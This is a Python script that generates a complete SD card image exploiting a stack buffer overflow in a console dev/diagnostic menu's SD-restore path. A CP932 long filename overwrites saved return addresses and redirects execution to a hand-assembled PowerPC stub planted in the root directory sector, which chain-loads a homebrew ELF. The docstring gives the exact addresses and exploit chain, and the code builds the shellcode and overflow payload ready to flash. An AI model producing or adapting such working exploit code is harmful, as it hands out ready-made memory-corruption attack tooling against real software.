#!/usr/bin/env python3
"""
writin_dirdy_build.py  --  portable, from-scratch SD-image builder for the
diag/dev-menu 1.10 (build 18eb3656) SD-restore exploit on NDEV/RVT hardware.

  * No base image required -- generates the whole FAT32 card image itself.
  * No binaries embedded in this script. It needs the savezelda loader.bin
    beside it (same one that ships with the release); pass --loader to override.
  * --save-id picks the save directory name the menu lists (not just RABA).
  * --elf drops in any homebrew ELF (shipped to the card as BOOT.ELF).

Usage:
    python3 writin_dirdy_build.py --elf myhomebrew.elf -o card.img
    python3 writin_dirdy_build.py --elf boot.elf --save-id ZELD --loader loader.bin -o card.img

Then flash card.img to an SD card (dd / Win32DiskImager -- the WHOLE image),
power-cycle the NDEV, reset+Z into the dev menu, SD menu -> title list (Y) ->
select your save -> A -> "Overwrite OK?" -> A.  savezelda boots BOOT.ELF.

----------------------------------------------------------------------------
HOW THE EXPLOIT WORKS  (build 18eb3656, every address hardware-verified)

1. THE BUG.  The menu's SD-restore path walks the selected save directory and
   converts each entry's FAT long filename (UTF-16LE) to CP932 (Shift-JIS),
   copying the result into a fixed stack buffer WITH NO LENGTH CHECK.  We give
   one entry ("L01" inside the save) a 130-byte CP932 long filename; converting
   it overflows the frame and overwrites two saved return addresses (at byte
   offsets 92 and 124 of the name), both set to 0x814B4760.

2. WHERE 0x814B4760 POINTS.  It is NOT menu code -- it is +0xC0 inside the FAT
   driver's root-directory block cache (0x814B46A0), which still holds the
   card's ROOT sector (the restore just enumerated root to find the save).  We
   plant a 264-byte PowerPC stub at offset +0xC0 of the root directory sector,
   so it lives at 0x814B4760 in that cache.  When the smashed return address
   pops, the CPU executes our stub.  (Those bytes are never parsed as real
   dirents: root enumeration ends at the 0x00 entry right after BOOT.ELF.)

3. STAGE-1 STUB.  Raw PPC (never touches the CP932 converter).  It calls the
   menu's own SD read wrapper READ=0x81347BAC on the mounted volume
   VOL=0x814262D0 (vtable+0x14, CMD18 multi-block; block# is PARTITION-relative,
   the driver adds 2048) to DMA a 38-sector blob from card block 7600
   (= physical sector 9648) into MEM1 at 0x81740000, invalidates stale cache
   lines over it (dcbi+icbi -- the menu's DMA path flushes dcache only), and
   jumps to 0x81740000.

4. BLOB = [ 96-byte trampoline ][ pristine savezelda loader.bin ][ zero pad ].
   The trampoline (freebird's stub2) copies the loader to its native link
   address 0x90000020 in MEM2 (mapped in the menu context -- no BAT/SDR1 setup)
   and jumps there.  savezelda brings up video, reads BOOT.ELF from the card
   root with its own SD driver, stages it at 0x90100000, validates, and runs it.

5. SAVE STRUCTURE.  The save dir (default name RABA) contains '.', '..', two
   decoy subdirs, then the 10 LFN entries + short entry "L01" carrying the
   130-byte overflow name.  The overflow fires while converting L01's name, so
   the save's deeper contents are never reached.  The save NAME is independent
   of the overflow -- change it freely with --save-id.

Build-specific: every address above is build 18eb3656.  Does nothing on retail
Wii or any other menu revision.  Flashing erases the whole SD card.
----------------------------------------------------------------------------
"""
import struct, argparse, hashlib, sys
from pathlib import Path

# ----- geometry (matches the proven image exactly) --------------------------
SECTOR     = 512
PART_START = 2048
TOTSEC32   = 262144                 # partition sectors (128 MiB)
RSVD, NFATS, FATSZ, SPC, DATA_SEC = 32, 2, 2032, 1, 4096
IMG_SECTORS = PART_START + TOTSEC32

# ----- exploit constants (build 18eb3656) -----------------------------------
STUB_OFF    = 0xC0
BLOCK_CACHE = 0x814B46A0
STUB_BASE   = BLOCK_CACHE + STUB_OFF       # 0x814B4760
VOL   = 0x814262D0
READ  = 0x81347BAC
DST   = 0x81740000
DST_UNCACHED = 0xC1740000
LINK  = 0x81740000
BLOCK, COUNT, BLOB_SIZE = 7600, 38, 0x4C00
BLOB_PHYS = (7600, PART_START + BLOCK, 13744)   # 7600, 9648, 13744
RABA_CLUS, L01_CLUS, D1_CLUS, D2_CLUS = 3, 31, 32, 33
CLUSTER3_SHA1 = "4b5ec6e9ff303e83e694b92b1b8723422c041f82"
LOADER_SHA1   = "e79af9feff38ce2ec217efce228a888d0a7b1166"   # the release savezelda loader

# ----- FAT32 reserved structures (generated, byte-for-byte as the proven image) -
def build_mbr():
    s=bytearray(SECTOR)
    pe=bytearray(16)
    pe[0]=0x00; pe[1:4]=bytes.fromhex('feffff'); pe[4]=0x0C; pe[5:8]=bytes.fromhex('feffff')
    struct.pack_into('<I',pe,8,PART_START); struct.pack_into('<I',pe,12,TOTSEC32)
    s[0x1BE:0x1CE]=pe; s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_bpb():
    s=bytearray(SECTOR)
    s[0:3]=bytes.fromhex('eb5a90'); s[3:11]=b'MSWIN4.1'
    struct.pack_into('<H',s,0x0B,SECTOR); s[0x0D]=SPC
    struct.pack_into('<H',s,0x0E,RSVD); s[0x10]=NFATS; s[0x15]=0xF8
    struct.pack_into('<H',s,0x18,9); struct.pack_into('<H',s,0x1A,2)
    struct.pack_into('<I',s,0x1C,PART_START)       # hidden sectors
    struct.pack_into('<I',s,0x20,TOTSEC32)
    struct.pack_into('<I',s,0x24,FATSZ)
    struct.pack_into('<I',s,0x2C,2)                # root cluster
    struct.pack_into('<H',s,0x30,1); struct.pack_into('<H',s,0x32,6)
    s[0x40]=0x80; s[0x42]=0x29
    struct.pack_into('<I',s,0x43,0x1a053106)       # volume id
    s[0x47:0x50]=b'DOLPHINSD'; s[0x52:0x5A]=b'FAT32   '   # label NUL-padded; fs type
    s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_fsinfo():
    s=bytearray(SECTOR)
    struct.pack_into('<I',s,0x000,0x41615252)
    struct.pack_into('<I',s,0x1E4,0x61417272)
    struct.pack_into('<I',s,0x1E8,258048)          # free count (unmaintained, as original)
    struct.pack_into('<I',s,0x1EC,3)               # next free hint
    struct.pack_into('<I',s,0x1FC,0xAA550000); return bytes(s)

def build_reserved():
    r=bytearray(RSVD*SECTOR)
    bpb=build_bpb(); fsi=build_fsinfo()
    r[0:SECTOR]=bpb; r[SECTOR:2*SECTOR]=fsi          # BPB + FSInfo
    r[6*SECTOR:7*SECTOR]=bpb; r[7*SECTOR:8*SECTOR]=fsi  # backups
    return bytes(r)

# ----- mini PPC assembler ---------------------------------------------------
def lis(rd,imm):      return 0x3C000000|(rd<<21)|(imm&0xFFFF)
def addi(rd,rs,imm):  return 0x38000000|(rd<<21)|(rs<<16)|(imm&0xFFFF)
def li(rd,imm):       return addi(rd,0,imm)
def lwz(rd,disp,ra):  return 0x80000000|(rd<<21)|(ra<<16)|(disp&0xFFFF)
def mr(rd,rs):        return 0x7C000378|(rs<<21)|(rd<<16)|(rs<<11)
def mtctr(rs):        return 0x7C0903A6|(rs<<21)
def bl(site,tgt):     return 0x48000001|((tgt-site)&0x3FFFFFC)
def bdnz(site,tgt):   return 0x42000000|((tgt-site)&0xFFFC)
def icbi(ra,rb):      return 0x7C0007AC|(ra<<16)|(rb<<11)
def dcbi(ra,rb):      return 0x7C0003AC|(ra<<16)|(rb<<11)
def ori(rd,rs,imm):   return 0x60000000|(rs<<21)|(rd<<16)|(imm&0xFFFF)
def rlwinm(ra,rs,sh,mb,me): return 0x54000000|(rs<<21)|(ra<<16)|(sh<<11)|(mb<<6)|(me<<1)
def cmpw(ra,rb):      return 0x7C000000|(ra<<16)|(rb<<11)
def mfmsr(rd):        return 0x7C0000A6|(rd<<21)
def mtmsr(rs):        return 0x7C000124|(rs<<21)
def beq(site,tgt):    return 0x41820000|((tgt-site)&0xFFFC)
def bne(site,tgt):    return 0x40820000|((tgt-site)&0xFFFC)
def b(site,tgt):      return 0x48000000|((tgt-site)&0x3FFFFFC)
SYNC,ISYNC,BCTR,NOP = 0x7C0004AC,0x4C00012C,0x4E800420,0x60000000
LWZU = lambda rd,disp,ra: 0x84000000|(rd<<21)|(ra<<16)|(disp&0xFFFF)
STWU = lambda rs,disp,ra: 0x94000000|(rs<<21)|(ra<<16)|(disp&0xFFFF)
DCBF_r15, ICBI_r15 = 0x7C0078AC, 0x7C007FAC

SIG_W0, SIG_W1 = 0x3DC08174, 0x39CE005C      # trampoline words 0,1 (= stub's signature check)

TRAMP_WORDS = [
    lis(14,0x8174), addi(14,14,0x5C), lis(15,0x9000), addi(15,15,0x1C),
    li(16,0x1300), mtctr(16), LWZU(17,4,14), STWU(17,4,15), 0x4200FFF8,
    lis(15,0x9000), addi(15,15,0x20), li(16,0x260), mtctr(16),
    DCBF_r15, ICBI_r15, addi(15,15,0x20), 0x4200FFF4, SYNC, ISYNC,
    lis(15,0x9000), addi(15,15,0x20), mtctr(15), BCTR, NOP,
]
TRAMP = b''.join(struct.pack('>I',x) for x in TRAMP_WORDS)
assert len(TRAMP) == 0x60

def build_stub(base):
    w=[]; labels={}; fixups=[]
    def L(n): labels[n]=base+4*len(w)
    def emit(x): w.append(x)
    def br(kind,tgt): fixups.append((len(w),kind,tgt)); w.append(0)
    emit(lis(3,0x8142)); emit(addi(3,3,0x62D0))
    emit(lis(4,DST>>16)); emit(li(5,BLOCK)); emit(li(6,COUNT))
    emit(lis(1,0x814A)); emit(addi(1,1,0x3F00)); emit(addi(7,1,-4))
    emit(bl(base+4*len(w),READ)); emit(mr(27,3))
    emit(lis(8,DST_UNCACHED>>16))
    emit(lis(10,SIG_W0>>16)); emit(ori(10,10,SIG_W0&0xFFFF))
    emit(lis(11,SIG_W1>>16)); emit(ori(11,11,SIG_W1&0xFFFF))
    emit(lwz(28,0,8)); emit(lwz(23,4,8)); emit(cmpw(28,10)); br('bne','poll')
    emit(cmpw(23,11)); br('beq','loaded')
    L('poll'); emit(lis(9,0x10))
    L('pl'); emit(lwz(28,0,8)); emit(cmpw(28,10)); br('bne','pnext')
    emit(lwz(23,4,8)); emit(cmpw(23,11)); br('beq','loaded')
    L('pnext'); emit(li(12,64)); emit(mtctr(12))
    L('pd'); emit(NOP); emit(bdnz(base+4*len(w),labels['pd']))
    emit(addi(9,9,-1)); emit(li(12,0)); emit(cmpw(9,12)); br('bne','pl')
    emit(li(29,0)); emit(lwz(26,-4,1)); emit(0x00000000)
    L('loaded'); emit(mfmsr(9)); emit(rlwinm(9,9,0,17,15)); emit(mtmsr(9)); emit(SYNC)
    emit(lis(9,LINK>>16)); emit(li(12,0x1000)); emit(mtctr(12))
    L('flush'); emit(dcbi(0,9)); emit(icbi(0,9)); emit(addi(9,9,0x20))
    emit(bdnz(base+4*len(w),labels['flush'])); emit(SYNC); emit(ISYNC)
    emit(lis(9,LINK>>16)); emit(lwz(28,0,9)); emit(cmpw(28,10)); br('bne','batfail')
    emit(lwz(23,4,9)); emit(cmpw(23,11)); br('bne','batfail')
    emit(lis(9,LINK>>16)); emit(mtctr(9)); emit(BCTR)
    L('batfail'); emit(li(29,0x1234)); emit(lwz(14,0,8)); emit(lwz(15,4,8)); emit(0x00000000)
    for idx,kind,tgt in fixups:
        site=base+4*idx
        w[idx]={'beq':beq,'bne':bne}.get(kind,b)(site,labels[tgt])
    return b''.join(struct.pack('>I',x) for x in w)

# ----- FAT dirents + LFN -----------------------------------------------------
def dirent(name11,attr,clus,size):
    e=bytearray(32); e[0:11]=name11; e[11]=attr
    e[0x14:0x16]=struct.pack('<H',(clus>>16)&0xFFFF)
    e[0x1A:0x1C]=struct.pack('<H',clus&0xFFFF)
    e[0x1C:0x20]=struct.pack('<I',size); return bytes(e)

def lfn_cksum(name11):
    s=0
    for ch in name11: s=(((s&1)<<7)+(s>>1)+ch)&0xFF
    return s

LFN_POS = (1,3,5,7,9,14,16,18,20,22,24,28,30)

def overflow_stream():
    s=bytearray(b'A'*130)
    s[0]=0x2F
    struct.pack_into('>I',s,92,STUB_BASE)
    struct.pack_into('>I',s,124,STUB_BASE)
    s[128]=0x2F; s[129]=0x41
    s=bytes(s)
    assert s.decode('cp932').encode('cp932')==s, "overflow name must round-trip CP932"
    assert 0x00 not in s and 0x80 not in s and 0xA0 not in s
    return s

def build_cluster3():
    """RABA dir sector: '.', '..', D1, D2, 10 LFN entries + L01 short entry."""
    stream = overflow_stream()
    uni = stream.decode('cp932')
    units = [ord(c) for c in uni] + [0x0000]
    units += [0xFFFF]*(130-len(units))
    short = b'L01        '
    ck = lfn_cksum(short)
    sec = bytearray(SECTOR)
    sec[0x00:0x20] = dirent(b'.          ',0x10,RABA_CLUS,0)
    sec[0x20:0x40] = dirent(b'..         ',0x10,2,0)
    sec[0x40:0x60] = dirent(b'D1         ',0x10,D1_CLUS,0)
    sec[0x60:0x80] = dirent(b'D2         ',0x10,D2_CLUS,0)
    NENT=10
    for seq in range(1,NENT+1):
        e=bytearray(32)
        e[0]=seq|(0x40 if seq==NENT else 0)
        e[11]=0x0F; e[12]=0; e[13]=ck
        chunk=units[(seq-1)*13:seq*13]
        for pp,u in zip(LFN_POS,chunk): struct.pack_into('<H',e,pp,u)
        off=0x80+(NENT-seq)*0x20          # highest seq first, physically
        sec[off:off+32]=e
    sec[0x1C0:0x1E0]=dirent(short,0x10,L01_CLUS,0)   # short entry the LFNs name
    return bytes(sec)

def empty_dir(self_clus):
    sec=bytearray(SECTOR)
    sec[0x00:0x20]=dirent(b'.          ',0x10,self_clus,0)
    sec[0x20:0x40]=dirent(b'..         ',0x10,RABA_CLUS,0)
    return bytes(sec)

def find_loader(arg):
    cands=[]
    if arg: cands.append(Path(arg))
    here=Path(__file__).resolve().parent
    cands += [here/'loader.bin', Path.cwd()/'loader.bin']
    for p in cands:
        if p.is_file(): return p.read_bytes(), p
    sys.exit("savezelda loader.bin not found. Put it next to this script or pass --loader PATH.\n"
             "(It ships with the writin'dirdy release; sha1 "+LOADER_SHA1+")")

# ----- main ------------------------------------------------------------------
def clus_off(n): return PART_START*SECTOR + (DATA_SEC+n-2)*SECTOR

def main():
    ap=argparse.ArgumentParser(description="Portable writin'dirdy SD image builder (diag 1.10 / 18eb3656).")
    ap.add_argument('--elf',required=True,help='homebrew ELF to boot (shipped as BOOT.ELF)')
    ap.add_argument('--save-id',default='RABA',help='save directory name the menu lists (1-8 chars, default RABA)')
    ap.add_argument('-o','--out',default='writin_dirdy_card.img',help='output image path')
    ap.add_argument('--loader',help='path to savezelda loader.bin (default: beside this script, or ./loader.bin)')
    a=ap.parse_args()

    sid=a.save_id.upper().encode('ascii','replace')
    if not (1<=len(sid)<=8) or any(c in b' \x00' for c in sid):
        sys.exit("save-id must be 1-8 non-space ASCII chars")
    name11=sid.ljust(8,b' ')[:8]+b'   '

    elf=Path(a.elf).read_bytes()
    if elf[:4]!=b'\x7fELF': sys.exit("--elf is not an ELF file")
    loader,loader_path=find_loader(a.loader)
    if hashlib.sha1(loader).hexdigest()!=LOADER_SHA1:
        print("warning: loader.bin sha1 != the known-good savezelda loader", file=sys.stderr)

    img=bytearray(IMG_SECTORS*SECTOR)
    img[0:SECTOR]=build_mbr()
    img[PART_START*SECTOR:PART_START*SECTOR+RSVD*SECTOR]=build_reserved()

    # ---- place BOOT.ELF: below the first blob span if it fits, else above all three
    be_clusters=(len(elf)+SECTOR-1)//SECTOR
    be_start=82 if 82+be_clusters<=1458 else 7700
    last_clus=2+(TOTSEC32-DATA_SEC)-1
    max_bytes=(last_clus-be_start+1)*SECTOR
    if be_start+be_clusters-1>last_clus:
        sys.exit("homebrew is %d bytes; max for this image is %d bytes (%.1f MiB). "
                 "savezelda can also only stage up to ~127 MiB in MEM2."
                 % (len(elf),max_bytes,max_bytes/2**20))
    blob_clusters=set()
    for ps in BLOB_PHYS:
        c0=ps-PART_START-DATA_SEC+2
        blob_clusters.update(range(c0,c0+COUNT))
    if any(c in blob_clusters for c in range(be_start,be_start+be_clusters)):
        sys.exit("homebrew too large / placement clash -- tell the builder author")

    # ---- FAT (two copies) ----
    fat=bytearray(FATSZ*SECTOR)
    def setfat(cl,val): struct.pack_into('<I',fat,cl*4,val&0x0FFFFFFF)
    setfat(0,0x0FFFFFF8); setfat(1,0x0FFFFFFF)
    for c in (2,RABA_CLUS,L01_CLUS,D1_CLUS,D2_CLUS): setfat(c,0x0FFFFFFF)
    for i in range(be_clusters):
        setfat(be_start+i, (be_start+i+1) if i<be_clusters-1 else 0x0FFFFFFF)
    for n in range(NFATS):
        o=(PART_START+RSVD+n*FATSZ)*SECTOR
        img[o:o+len(fat)]=fat

    # ---- root cluster: save dir + BOOT.ELF + stub @ +0xC0 ----
    stub=build_stub(STUB_BASE)
    assert len(stub)<=SECTOR-STUB_OFF
    r=clus_off(2)
    img[r:r+32]    = dirent(name11,0x10,RABA_CLUS,0)
    img[r+32:r+64] = dirent(b'BOOT    ELF',0x20,be_start,len(elf))
    # (+0x40 stays 0x00 -> root enumeration ends here; stub bytes below are never parsed)
    img[r+STUB_OFF:r+STUB_OFF+len(stub)] = stub

    # ---- save directory + its decoy subdirs ----
    c3=build_cluster3()
    assert hashlib.sha1(c3).hexdigest()==CLUSTER3_SHA1, "cluster3 drifted from proven bytes"
    img[clus_off(RABA_CLUS):clus_off(RABA_CLUS)+SECTOR]=c3
    for cn in (L01_CLUS,D1_CLUS,D2_CLUS):
        img[clus_off(cn):clus_off(cn)+SECTOR]=empty_dir(cn)

    # ---- BOOT.ELF payload ----
    for i in range(be_clusters):
        o=clus_off(be_start+i)
        img[o:o+SECTOR]=elf[i*SECTOR:(i+1)*SECTOR].ljust(SECTOR,b'\x00')

    # ---- blob (trampoline + pristine loader) at the three fixed sectors ----
    blob=TRAMP+loader
    assert len(blob)<=BLOB_SIZE, "trampoline+loader exceeds blob window"
    blob=blob+b'\x00'*(BLOB_SIZE-len(blob))
    for ps in BLOB_PHYS:
        img[ps*SECTOR:ps*SECTOR+BLOB_SIZE]=blob

    # ---- self-verification ----
    assert img[r:r+11]==name11
    assert struct.unpack_from('>I',overflow_stream(),92)[0]==STUB_BASE
    liveblk=PART_START+BLOCK
    assert img[liveblk*SECTOR:liveblk*SECTOR+8]==struct.pack('>II',SIG_W0,SIG_W1)
    Path(a.out).write_bytes(img)
    print("wrote %s  (%d bytes)" % (a.out,len(img)))
    print("  save id   : %s  -> directory '%s'" % (sid.decode(), name11.decode().rstrip()))
    print("  BOOT.ELF  : %s  (%d bytes, %d clusters @ cluster %d)" % (a.elf,len(elf),be_clusters,be_start))
    print("  loader    : %s  (sha1 %s)" % (loader_path, hashlib.sha1(loader).hexdigest()))
    print("  stub @ 0x%08X, blob @ phys sectors %s" % (STUB_BASE, ", ".join(map(str,BLOB_PHYS))))
    print("Flash the whole image to SD, power-cycle, reset+Z, SD menu -> title list -> '%s' -> A -> A." % sid.decode())

if __name__=='__main__':
    main()
